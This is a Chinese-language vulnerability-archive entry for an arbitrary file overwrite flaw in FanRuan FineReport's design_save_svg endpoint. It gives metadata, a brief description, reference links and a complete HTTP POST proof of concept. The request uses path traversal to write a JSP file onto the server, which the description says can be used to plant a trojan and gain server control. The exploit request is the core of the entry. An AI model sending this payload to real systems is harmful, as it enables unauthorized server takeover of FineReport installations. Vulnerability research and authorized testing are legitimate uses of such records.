---
title: 帆软报表 design_save_svg 存在任意文件覆盖漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 帆软
product: 帆软FineReport报表
published: '2022-08-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/6f915c4d-fa4e-4f20-badc-4e7903f19313
biupoc_url: https://poc.biu.life/ti/0x1FcRgjJED1EQSsQMNHSfeUDO0vfACb0VwEcEVwMOnMqnjlzcY4-w12ciUHmlYVYdApFutf5PIluR2kDyxiWu0ZDBQp4t8hNhBPqUj6MdDQX9rkcEE
references:
- https://stack.chaitin.com/vuldb/detail/6f915c4d-fa4e-4f20-badc-4e7903f19313
- https://www.saury.net/1443.html
- https://blog.csdn.net/lhh134/article/details/135605627
- https://blog.hackall.cn/cverecurrent/926.html
- https://rce.moe/2021/05/20/fanruanupload/
- https://rich4rd.cc/2021/04/09/%E5%B8%86%E8%BD%AF-V9-Getshell/
- https://avd.aliyun.com/detail?id=AVD-2022-1113414
- https://github.com/projectdiscovery/nuclei-templates/issues/7978
---

# 帆软报表 design_save_svg 存在任意文件覆盖漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0x1FcRgjJED1EQSsQMNHSfeUDO0vfACb0VwEcEVwMOnMqnjlzcY4-w12ciUHmlYVYdApFutf5PIluR2kDyxiWu0ZDBQp4t8hNhBPqUj6MdDQX9rkcEE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：帆软FineReport报表
- **收录日期**：2022-08-18
- **PoC 状态**：Public

## 描述

由于在初始化svg文件时，未对传入的参数做限制，导致可以对已存在的文件覆盖写入数据，从而通过将木马写入jsp文件中获取服务器权限。

## PoC

```http
POST /WebReport/ReportServer?op=svginit&cmd=design_save_svg&filePath=chartmapsvg/../../../../WebReport/heawvb.svg.jsp HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 171
Content-Type: text/xml;charset=UTF-8
User-Agent: Mozilla/5.0 (Windows NT 6.3; Trident/7.0; rv 11.0) like Gecko

{"__CONTENT__":"<%out.println(\"227d4799c34cd32cd4d1316f249deb50\");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>","__CHARSET__":"UTF-8"}
```

独立文件：[`pocs/2022/2022_帆软报表-design-save-svg-存在任意文件覆盖漏洞.http`](../../pocs/2022/2022_帆软报表-design-save-svg-存在任意文件覆盖漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/6f915c4d-fa4e-4f20-badc-4e7903f19313
- https://www.saury.net/1443.html
- https://blog.csdn.net/lhh134/article/details/135605627
- https://blog.hackall.cn/cverecurrent/926.html
- https://rce.moe/2021/05/20/fanruanupload/
- https://rich4rd.cc/2021/04/09/%E5%B8%86%E8%BD%AF-V9-Getshell/
- https://avd.aliyun.com/detail?id=AVD-2022-1113414
- https://github.com/projectdiscovery/nuclei-templates/issues/7978
